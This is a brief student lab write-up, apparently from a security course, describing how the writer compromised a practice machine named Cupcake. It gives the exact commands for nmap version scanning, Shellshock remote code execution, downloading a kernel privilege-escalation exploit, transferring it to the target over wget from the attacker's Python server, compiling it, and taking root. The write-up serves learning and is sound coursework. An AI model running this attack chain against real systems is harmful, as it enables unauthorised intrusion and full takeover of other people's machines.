I used the `-sV` flag in nmap to determine the version of the service exposed by Cupcake.

I used the `-o` flag when using nmaptocsv to send it to an output. Used `-d ','` to set the delimiter to a comma. 

For remote code execution, I used http-shellshock. The exact command I used was: `sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/redhat-release" 10.0.5.23`

To escalate privilege I used `searchsploit Linux Kernal` then pulled down the exploit using `searchsploit -m 40839`.

To transfer tfiles using python and wget I used `python3 -m http.server 8989` on Kali and then on Cupcake I used `wget HTTP://[kaliip]:8989/[file]`

After transferring the exploit to cupcake I complied the exploit using `gcc 40839.c -o moo -lpthread -lcrypt`. I then executed ./moo and created a password for the root user.

Reflection: In this lab, I learned a lot about different exploits and how to utilize them. This was a major step up from anything I had done previously. I had done stuff with Metasploit in the past and finding my own exploits was an interesting challenge.